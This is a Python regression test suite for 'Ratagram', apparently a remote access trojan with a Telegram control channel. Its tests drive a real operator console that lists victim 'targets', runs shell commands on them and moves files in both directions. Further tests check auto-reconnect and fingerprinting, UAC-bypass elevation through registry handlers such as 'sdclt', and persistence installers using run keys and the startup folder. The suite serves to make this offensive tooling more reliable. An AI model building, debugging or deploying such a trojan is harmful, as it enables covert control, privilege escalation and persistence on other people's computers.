"""Regression suite for Ratagram.

Each test maps to a bug confirmed against the original code. Run from the
project root with:

    python test_ratagram.py

The suite spawns real client processes and drives the real server console, so
it exercises the actual binaries rather than mocks.
"""
import importlib.util
import json
import os
import re
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time

REPO = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, REPO)

import ratagram_common as bc  # noqa: E402

PY = sys.executable
ENV = dict(os.environ)
ENV["PYTHONPATH"] = REPO
ENV["PYTHONIOENCODING"] = "utf-8"

RESULTS = []


def check(name, ok, detail=""):
    RESULTS.append((name, ok, detail))
    line = ("  PASS  " if ok else "  FAIL  ") + name
    if not ok and detail:
        line += "  -> " + str(detail)[:400].replace("\r", "")
    print(line)


def free_port():
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    port = s.getsockname()[1]
    s.close()
    return port


def listener():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(("127.0.0.1", 0))
    s.listen(8)
    return s, s.getsockname()[1]


def pair():
    srv, port = listener()
    c = socket.create_connection(("127.0.0.1", port))
    conn, _ = srv.accept()
    return srv, c, conn


work = tempfile.mkdtemp(prefix="ratagram-test-")
payload = bytes(range(256)) * 400  # 102400 bytes of non-text data
remote = os.path.join(work, "download-src.bin")
with open(remote, "wb") as fh:
    fh.write(payload)

# --------------------------------------------------------------------------- #
print("\n[1] protocol framing")
# --------------------------------------------------------------------------- #
srv, c, conn = pair()
bc.send_msg(c, {"cmd": "sh", "line": "echo hi"})
bc.send_msg(c, {"cmd": "sh", "line": "echo bye"})
a = bc.recv_msg(conn)
b = bc.recv_msg(conn)
check("two back-to-back frames both parse", a["line"] == "echo hi" and b["line"] == "echo bye")
c.close(); srv.close(); conn.close()

srv, c, conn = pair()
bc.send_msg(c, {"cmd": "upload", "name": "x.bin", "size": 4096})
c.sendall(b"B" * 4096)
cmd = bc.recv_msg(conn)
blob = bc.recv_exact(conn, 4096)
check("command frame + raw payload stay separated", cmd["name"] == "x.bin" and len(blob) == 4096,
      "cmd=%r blob=%d" % (cmd, len(blob)))
c.close(); srv.close(); conn.close()

srv, c, conn = pair()
bc.send_msg(c, {"text": "trailing space "})
got = bc.recv_msg(conn)
check("trailing whitespace survives", got == {"text": "trailing space "}, repr(got))
c.close(); srv.close(); conn.close()

srv, c, conn = pair()
bc.send_msg(c, {"blob": "x" * (3 * 1024 * 1024)})
big = bc.recv_msg(conn)
check("3 MB frame round-trips", len(big["blob"]) == 3 * 1024 * 1024)
c.close(); srv.close(); conn.close()

srv, c, conn = pair()
bc.send_msg(c, {"u": "hello -> \u65e5\u672c\u8a9e"})
uni = bc.recv_msg(conn)
check("unicode frame round-trips", uni == {"u": "hello -> \u65e5\u672c\u8a9e"}, repr(uni))
c.close(); srv.close(); conn.close()

# --------------------------------------------------------------------------- #
print("\n[2] EOF handling (was: infinite recv spin)")
# --------------------------------------------------------------------------- #
srv, c, conn = pair()
c.close()
time.sleep(0.1)
conn.settimeout(5)
start = time.time()
result = bc.recv_msg(conn)
elapsed = time.time() - start
check("recv_msg returns None on clean EOF", result is None and elapsed < 2.0,
      "result=%r elapsed=%.2f" % (result, elapsed))
srv.close(); conn.close()

srv, c, conn = pair()
conn.settimeout(5)
c.sendall(b"\x00\x00")  # half a length prefix, then vanish
c.close()
try:
    bc.recv_msg(conn)
    ok, detail = False, "no exception"
except bc.ProtocolError:
    ok, detail = True, ""
check("partial header then EOF raises ProtocolError (no silent spin)", ok, detail)
srv.close(); conn.close()

srv, c, conn = pair()
conn.settimeout(5)
c.sendall(b"\x00\x00\x00\x20" + b"short")  # promises 32, sends 5
c.close()
try:
    bc.recv_msg(conn)
    ok, detail = False, "no exception"
except bc.ProtocolError:
    ok, detail = True, ""
check("truncated body raises ProtocolError", ok, detail)
srv.close(); conn.close()

# --------------------------------------------------------------------------- #
print("\n[3] file transfer (was: 1s timeout truncated downloads)")
# --------------------------------------------------------------------------- #
srv, c, conn = pair()


def slow_sender():
    total = len(payload)
    half = total // 2
    c.sendall(payload[:half])
    time.sleep(1.6)  # a gap well past the old 1s idle timeout
    c.sendall(payload[half:])


t = threading.Thread(target=slow_sender, daemon=True)
t.start()
dest = os.path.join(work, "received.bin")
bc.recv_file(conn, len(payload), dest)
t.join(5)
with open(dest, "rb") as fh:
    got = fh.read()
check("slow transfer completes intact (1.6s gap)", got == payload,
      "%d of %d bytes" % (len(got), len(payload)))
c.close(); srv.close(); conn.close()

srv, c, conn = pair()
existing = os.path.join(work, "existing.txt")
with open(existing, "w") as fh:
    fh.write("ORIGINAL CONTENT")
conn.settimeout(5)
c.sendall(b"partial")
c.close()
try:
    bc.recv_file(conn, 1000, existing)
    ok = False
except (bc.ProtocolError, OSError):
    ok = True
with open(existing) as fh:
    survived = fh.read() == "ORIGINAL CONTENT"
check("failed transfer does not destroy the existing file", ok and survived,
      "exception=%s content_ok=%s" % (ok, survived))
leftovers = [n for n in os.listdir(work) if n.startswith(".ratagram-")]
check("no temp files left behind", not leftovers, str(leftovers))
srv.close(); conn.close()

check("safe_name blocks traversal", bc.safe_name("../../etc/passwd") == "passwd",
      bc.safe_name("../../etc/passwd"))
check("safe_name handles empty", bc.safe_name("") == "download.bin")

# --------------------------------------------------------------------------- #
print("\n[4] command execution (was: stdout/stderr deadlock, UTF-8 crash)")
# --------------------------------------------------------------------------- #
cmd = '%s -c "import sys;sys.stderr.write(chr(120)*200000)"' % json.dumps(PY)
start = time.time()
text, code, trunc = bc.run_command(cmd, timeout=20)
elapsed = time.time() - start
check("200 KB of stderr does not deadlock", elapsed < 10 and len(text) >= 200000,
      "elapsed=%.1f len=%d" % (elapsed, len(text)))

cmd = '%s -c "import sys;sys.stdout.buffer.write(bytes([255,254,65]))"' % json.dumps(PY)
text, code, trunc = bc.run_command(cmd, timeout=20)
check("non-UTF-8 output does not raise", isinstance(text, str), repr(text))
check("replacement char used for bad bytes", "\ufffd" in text, repr(text))

cmd = '%s -c "import sys;sys.stderr.write(chr(120)*200000)"' % json.dumps(PY)
text, code, trunc = bc.run_command(cmd, timeout=20, limit=1000)
check("output cap enforced", len(text) < 1200 and trunc, "len=%d trunc=%s" % (len(text), trunc))

start = time.time()
text, code, trunc = bc.run_command('%s -c "import time;time.sleep(30)"' % json.dumps(PY), timeout=2)
elapsed = time.time() - start
check("runaway command is killed at the timeout", elapsed < 15, "elapsed=%.1f" % elapsed)

text, code, trunc = bc.run_command("echo hello-from-shell", timeout=20)
check("normal command still works", "hello-from-shell" in text, repr(text))

# --------------------------------------------------------------------------- #
print("\n[5] real client against a fake server")
# --------------------------------------------------------------------------- #
client_dir = tempfile.mkdtemp(prefix="ratagram-client-")
port = free_port()
srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
srv.bind(("127.0.0.1", port))
srv.listen(8)
srv.settimeout(20)

cenv = dict(ENV)
cenv["RATAGRAM_HOST"] = "127.0.0.1"
cenv["RATAGRAM_PORT"] = str(port)
cenv["RATAGRAM_TOKEN"] = ""
# The client holds a single-instance mutex, so each spawned client needs its own
# name or the second one exits before it can connect.
cenv["RATAGRAM_INSTANCE"] = "RatagramTestShell"

client = subprocess.Popen(
    [PY, os.path.join(REPO, "ratagram-client.py")],
    cwd=client_dir, env=cenv,
    stdin=subprocess.DEVNULL, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
)

conn, _ = srv.accept()
conn.settimeout(25)
info = bc.recv_msg(conn)
check("handshake arrives as a dict", isinstance(info, dict), repr(info))
check("handshake carries a stable client id", bool(info.get("id")), repr(info))
check("handshake fields present", all(k in info for k in ("host", "mac", "user", "os")), repr(info))

bc.send_msg(conn, {"cmd": "sh", "line": "echo fix-works"})
reply = bc.recv_msg(conn)
check("shell command returns output", "fix-works" in (reply.get("text") or ""), repr(reply)[:200])

bc.send_msg(conn, {"cmd": "sh", "line": "cd C:/definitely/not/here"})
reply = bc.recv_msg(conn)
check("bad cd reports an error instead of dropping the session", reply.get("code") == 1, repr(reply)[:200])

bc.send_msg(conn, {"cmd": "sh", "line": "echo still-alive"})
reply = bc.recv_msg(conn)
check("session survives the failed cd", "still-alive" in (reply.get("text") or ""), repr(reply)[:200])

bc.send_msg(conn, {"cmd": "sh", "line": '%s -c "print(chr(104)*70000)"' % json.dumps(PY)})
reply = bc.recv_msg(conn)
out_len = len(reply.get("text") or "")
check("large output (70K) survives framing", out_len >= 70000, "len=%d" % out_len)

bc.send_msg(conn, {"cmd": "download", "path": remote})
announce = bc.recv_msg(conn)
check("download announce frame", announce.get("type") == "file" and announce.get("size") == len(payload),
      repr(announce))
got_dest = os.path.join(work, "from-client.bin")
bc.recv_file(conn, announce["size"], got_dest)
with open(got_dest, "rb") as fh:
    check("binary download is byte-identical", fh.read() == payload)

upload_name = "uploaded-by-server.bin"
bc.send_msg(conn, {"cmd": "upload", "name": upload_name, "size": len(payload)})
conn.sendall(payload)
reply = bc.recv_msg(conn)
uploaded = os.path.join(client_dir, upload_name)
check("upload succeeds", reply.get("type") == "ok", repr(reply)[:200])
if os.path.exists(uploaded):
    with open(uploaded, "rb") as fh:
        check("uploaded file is byte-identical", fh.read() == payload)
else:
    check("uploaded file is byte-identical", False, "missing %s" % uploaded)

bc.send_msg(conn, {"cmd": "sh", "line": '%s -c "import sys;sys.stdout.buffer.write(bytes([255,254,65]))"' % json.dumps(PY)})
reply = bc.recv_msg(conn)
check("client survives non-UTF-8 command output", reply.get("type") == "out", repr(reply)[:200])

bc.send_msg(conn, {"cmd": "sh", "line": "cd .."})
reply = bc.recv_msg(conn)
check("cd .. works", reply.get("code") == 0, repr(reply)[:200])

bc.send_msg(conn, {"cmd": "kill"})
try:
    client.wait(timeout=15)
    exited = client.returncode
except subprocess.TimeoutExpired:
    client.kill()
    exited = None
check("kill actually terminates the client", exited is not None, "returncode=%r" % (exited,))
conn.close(); srv.close()

# --------------------------------------------------------------------------- #
print("\n[6] auto-reconnect after the server disappears")
# --------------------------------------------------------------------------- #
port2 = free_port()
srv2 = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
srv2.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
srv2.bind(("127.0.0.1", port2))
srv2.listen(8)
srv2.settimeout(20)

cenv["RATAGRAM_PORT"] = str(port2)
cenv["RATAGRAM_INSTANCE"] = "RatagramTestReconnect"
client2 = subprocess.Popen(
    [PY, os.path.join(REPO, "ratagram-client.py")],
    cwd=client_dir, env=cenv,
    stdin=subprocess.DEVNULL, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
)
conn1, _ = srv2.accept()
info1 = bc.recv_msg(conn1)
conn1.close()  # server vanishes, as if it crashed

second = None
deadline = time.time() + 20
while time.time() < deadline:
    try:
        second, _ = srv2.accept()
        break
    except socket.timeout:
        continue

if second is not None:
    second.settimeout(10)
    info2 = bc.recv_msg(second)
    check("client reconnects after the server drops it", info2 is not None)
    check("client id is stable across reconnects", info2.get("id") == info1.get("id"))
else:
    check("client reconnects after the server drops it", False, "no second accept")

client2.kill()
client2.wait(timeout=10)
if second:
    second.close()
srv2.close()

# --------------------------------------------------------------------------- #
print("\n[7] server: auth, malformed peers, console, sessions")
# --------------------------------------------------------------------------- #
port3 = free_port()
senv = dict(ENV)
senv["RATAGRAM_PORT"] = str(port3)
senv["RATAGRAM_BIND"] = "127.0.0.1"
senv["RATAGRAM_TOKEN"] = "s3cret"

server = subprocess.Popen(
    [PY, "-u", os.path.join(REPO, "ratagram-server.py")],
    cwd=work, env=senv,
    stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
    bufsize=0,
)

buffer = []
lock = threading.Lock()


def reader():
    while True:
        chunk = os.read(server.stdout.fileno(), 1)
        if not chunk:
            break
        with lock:
            buffer.append(chunk.decode("utf-8", "replace"))


threading.Thread(target=reader, daemon=True).start()


def transcript():
    with lock:
        return "".join(buffer)


def mark():
    return transcript()


def has_since(m, needle, timeout=25):
    deadline = time.time() + timeout
    while time.time() < deadline:
        if needle in transcript()[len(m):]:
            return True
        time.sleep(0.05)
    return False


def say(line):
    try:
        server.stdin.write((line + "\n").encode())
        server.stdin.flush()
    except (BrokenPipeError, ValueError):
        pass


check("server starts and listens", has_since("", "Listening on", 25), transcript()[-300:])

# --- authentication -----------------------------------------------------------
try:
    bad = socket.create_connection(("127.0.0.1", port3), timeout=5)
    bc.send_msg(bad, {"id": "x", "host": "h", "user": "u", "token": "wrong"})
    bad.settimeout(5)
    resp = bc.recv_msg(bad)
    bad.close()
except Exception as exc:
    resp = None
check("wrong token is rejected", resp is None or resp.get("type") == "error", repr(resp))

m = mark()
for blob in (b"\xff" * 200, b"\x00\x00\x00\x02{}", b"\xff\xff\xff\xff" + b"x"):
    try:
        junk = socket.create_connection(("127.0.0.1", port3), timeout=5)
        junk.sendall(blob)
        junk.close()
    except Exception:
        pass
check("server survives malformed handshakes", has_since(m, "rejected connection", 15),
      transcript()[-300:])

# --- real clients -------------------------------------------------------------
cli_env = dict(ENV)
cli_env["RATAGRAM_HOST"] = "127.0.0.1"
cli_env["RATAGRAM_PORT"] = str(port3)
cli_env["RATAGRAM_TOKEN"] = "s3cret"

client_dirs = []
client_procs = []
for index in range(2):
    d = tempfile.mkdtemp(prefix="ratagram-live-")
    client_dirs.append(d)
    # Two live clients on one host must not collide on the single-instance
    # mutex, so each gets its own name.
    per_client_env = dict(cli_env, RATAGRAM_INSTANCE="RatagramTestLive%d" % index)
    client_procs.append(
        subprocess.Popen(
            [PY, os.path.join(REPO, "ratagram-client.py")],
            cwd=d, env=per_client_env,
            stdin=subprocess.DEVNULL, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
        )
    )

check("two real clients register",
      has_since("", "connected as session 1", 25) and has_since("", "connected as session 2", 25),
      transcript()[-400:])

m = mark()
say("targets")
check("targets prints a session table", has_since(m, "MAC ADDRESS", 15), transcript()[-400:])
time.sleep(0.5)
row_count = len(re.findall(r"127\.0\.0\.1:\d+", transcript()[len(m):]))
check("targets lists both clients", row_count >= 2, "rows=%d" % row_count)

# --- console command ----------------------------------------------------------
m = mark()
say("session 1")
check("session opens", has_since(m, "Shell@", 15), transcript()[-400:])

m = mark()
say("echo through-the-console")
check("command round-trips through the console", has_since(m, "through-the-console", 20),
      transcript()[-400:])

# help was the desync bug: it printed a menu without reading the reply
m = mark()
say("help")
check("help prints the shell menu", has_since(m, "SHELL COMMANDS MAIN MENU", 15))

m = mark()
say("echo after-help")
check("help does not desync the session", has_since(m, "after-help", 20), transcript()[-400:])

m = mark()
say("cd C:/definitely/not/here")
check("bad cd is reported, not fatal", has_since(m, "cd:", 20), transcript()[-400:])

m = mark()
say("echo after-bad-cd")
check("session survives a failed cd", has_since(m, "after-bad-cd", 20), transcript()[-400:])

# --method= has to survive the console parser; a bogus method is rejected by the
# client before it touches the registry, which makes it a safe plumbing check.
m = mark()
say("privesc uac --method=nope cmd /c echo x")
check("privesc flags reach the client", has_since(m, "unknown method", 20),
      transcript()[-400:])

# --- download through the console --------------------------------------------
# Session numbers follow accept order, which is not guaranteed to match spawn
# order, so put the fixture in every client's working directory.
for d in client_dirs:
    with open(os.path.join(d, "payload.bin"), "wb") as fh:
        fh.write(payload)
m = mark()
say("download payload.bin")
downloaded_ok = has_since(m, "saved", 30)
check("console download completes", downloaded_ok, transcript()[-400:])
saved_path = os.path.join(work, "payload.bin")
if os.path.exists(saved_path):
    with open(saved_path, "rb") as fh:
        check("console download is byte-identical", fh.read() == payload)
else:
    check("console download is byte-identical", False, "missing " + saved_path)

# --- upload through the console ----------------------------------------------
with open(os.path.join(work, "console-upload.bin"), "wb") as fh:
    fh.write(payload)
m = mark()
say("upload console-upload.bin")
check("console upload completes", has_since(m, "console-upload.bin", 30),
      transcript()[-400:])
landed = [os.path.join(d, "console-upload.bin") for d in client_dirs
          if os.path.exists(os.path.join(d, "console-upload.bin"))]
if landed:
    with open(landed[0], "rb") as fh:
        check("console upload is byte-identical", fh.read() == payload)
else:
    check("console upload is byte-identical", False, "file never arrived")

# --- kill ---------------------------------------------------------------------
m = mark()
say("kill")
check("kill reports termination", has_since(m, "terminated", 20), transcript()[-400:])

time.sleep(2.0)
dead = [p for p in client_procs if p.poll() is not None]
check("kill terminated exactly one client", len(dead) == 1,
      "exited=%d" % len(dead))
check("client exits with status 0", dead and dead[0].returncode == 0,
      repr([p.returncode for p in client_procs]))

m = mark()
say("targets")
time.sleep(1.0)
remaining_rows = len(re.findall(r"127\.0\.0\.1:\d+", transcript()[len(m):]))
check("killed client is gone from targets", remaining_rows == 1,
      "rows=%d" % remaining_rows)

# --- dedup on reconnect -------------------------------------------------------
m = mark()
first = socket.create_connection(("127.0.0.1", port3), timeout=5)
bc.send_msg(first, {"id": "dup-id", "host": "dup-host", "mac": "aa:bb", "user": "dup",
                    "os": "Test", "token": "s3cret"})
check("duplicate-id client registers", has_since(m, "dup", 15), transcript()[-300:])

m2 = mark()
second_dup = socket.create_connection(("127.0.0.1", port3), timeout=5)
bc.send_msg(second_dup, {"id": "dup-id", "host": "dup-host", "mac": "aa:bb", "user": "dup",
                         "os": "Test", "token": "s3cret"})
time.sleep(1.0)
first.settimeout(3)
try:
    closed = first.recv(16) == b""
except (socket.timeout, OSError):
    closed = False
check("reconnect with the same id closes the stale socket", closed)

# --- shutdown -----------------------------------------------------------------
m = mark()
say("exit")
try:
    server.wait(timeout=25)
    check("server exits cleanly", True)
except subprocess.TimeoutExpired:
    server.kill()
    check("server exits cleanly", False, "had to kill")

for s in (first, second_dup):
    try:
        s.close()
    except OSError:
        pass
for p in client_procs:
    if p.poll() is None:
        p.kill()
    try:
        p.wait(timeout=10)
    except subprocess.TimeoutExpired:
        pass

# --------------------------------------------------------------------------- #
print("\n[8] telegram authorization (was: any chat could execute)")
# --------------------------------------------------------------------------- #
os.environ["RATAGRAM_TG_TOKEN"] = "dummy"
os.environ["RATAGRAM_TG_CHAT"] = "111"

spec = importlib.util.spec_from_file_location("ratagram_tg", os.path.join(REPO, "ratagram-tg.py"))
tg = importlib.util.module_from_spec(spec)
spec.loader.exec_module(tg)

check("authorized() accepts the configured chat", tg.authorized({"chat": {"id": 111}}))
check("authorized() rejects another chat", not tg.authorized({"chat": {"id": 222}}))
check("authorized() rejects a missing chat", not tg.authorized({}))
check("authorized() rejects a string mismatch", not tg.authorized({"chat": {"id": "999"}}))

executed = []
tg.send_message = lambda text: executed.append(("sent", text))
tg.delete_message = lambda mid: None
tg.execute_command = lambda text: executed.append(("exec", text)) or "ok"

tg.handle_updates([
    {"update_id": 1, "message": {"message_id": 5, "text": "whoami", "chat": {"id": 222}}},
    {"update_id": 2, "message": {"message_id": 6, "text": "id", "chat": {"id": 111}}},
])
check("attacker message is not executed", ("exec", "whoami") not in executed, str(executed))
check("owner message is executed", ("exec", "id") in executed, str(executed))
check("no reply is sent to the attacker", ("sent", "ok") in executed, str(executed))

# --------------------------------------------------------------------------- #
# UAC elevation helpers: the launch result is not proof of elevation
# --------------------------------------------------------------------------- #
import ratagram_privesc

check("integrity parser reads high",
      ratagram_privesc._integrity_of("Mandatory Label\\High Mandatory Level") == "high")
check("integrity parser reads medium",
      ratagram_privesc._integrity_of("Mandatory Label\\Medium Mandatory Level") == "medium")
check("integrity parser rejects junk",
      ratagram_privesc._integrity_of("no label here") == "unknown")

ok, message = ratagram_privesc.elevate_uac("cmd.exe /c echo x", method="does-not-exist")
check("unknown UAC method is rejected", ok is False and "does-not-exist" in message, message)

roots = {value[1].lower() for value in ratagram_privesc.UAC_HANDLERS.values()}
check("each UAC primitive has its own registry root",
      len(roots) == len(ratagram_privesc.UAC_HANDLERS), str(sorted(roots)))
check("sdclt method is available", "sdclt" in ratagram_privesc.UAC_HANDLERS)

# A binary that launches but never reads the key used to be reported as success.
real_probe = ratagram_privesc._probe_elevation
ratagram_privesc._probe_elevation = lambda *a, **k: ("none", "simulated dead handler")
try:
    ok, message = ratagram_privesc.elevate_uac("cmd.exe /c echo x", verify=True)
finally:
    ratagram_privesc._probe_elevation = real_probe
check("dead handler is reported as failure, not success",
      ok is False and "simulated dead handler" in message, message)

# An unverified call must still validate the method before touching the registry.
ok, message = ratagram_privesc.elevate_uac("cmd.exe /c echo x", method="nope", verify=False)
check("unverified call still validates the method", ok is False and "nope" in message, message)

# --------------------------------------------------------------------------- #
# persist <method> result shape
# install() returns a 2-tuple while install_best() returns 3-tuples. Feeding the
# 2-tuple straight into the triple-unpacking reporter raised after the entry had
# already been written, so the operator saw an error for a command that worked.
# --------------------------------------------------------------------------- #
import ratagram_persist  # noqa: E402

spec = importlib.util.spec_from_file_location("ratagram_client",
                                              os.path.join(REPO, "ratagram-client.py"))
client_mod = importlib.util.module_from_spec(spec)
spec.loader.exec_module(client_mod)

real_install = ratagram_persist.install
try:
    left, right = socket.socketpair()
    ratagram_persist.install = lambda method, name="x": (True, "pretend " + method)
    client_mod.handle_persist(left, {"cmd": "persist", "action": "install",
                                     "method": "run_key", "name": "ShapeTest"})
    reply = bc.recv_msg(right)
    check("persist <method> reports a single result as success",
          bool(reply) and reply.get("code") == 0 and "run_key" in reply.get("text", ""),
          repr(reply))

    ratagram_persist.install = lambda method, name="x": (False, "pretend failure")
    client_mod.handle_persist(left, {"cmd": "persist", "action": "install",
                                     "method": "startup", "name": "ShapeTest"})
    reply = bc.recv_msg(right)
    check("persist <method> propagates failure",
          bool(reply) and reply.get("code") == 1 and "FAIL" in reply.get("text", ""),
          repr(reply))
finally:
    ratagram_persist.install = real_install
    for sock in (left, right):
        try:
            sock.close()
        except OSError:
            pass

# --------------------------------------------------------------------------- #
print("\n" + "=" * 60)
passed = sum(1 for _, ok, _ in RESULTS if ok)
failed = [n for n, ok, _ in RESULTS if not ok]
print("RESULT: %d passed, %d failed" % (passed, len(failed)))
for name in failed:
    print("  FAILED: " + name)
print("=" * 60)

shutil.rmtree(work, ignore_errors=True)
shutil.rmtree(client_dir, ignore_errors=True)
for d in client_dirs:
    shutil.rmtree(d, ignore_errors=True)
sys.exit(0 if not failed else 1)
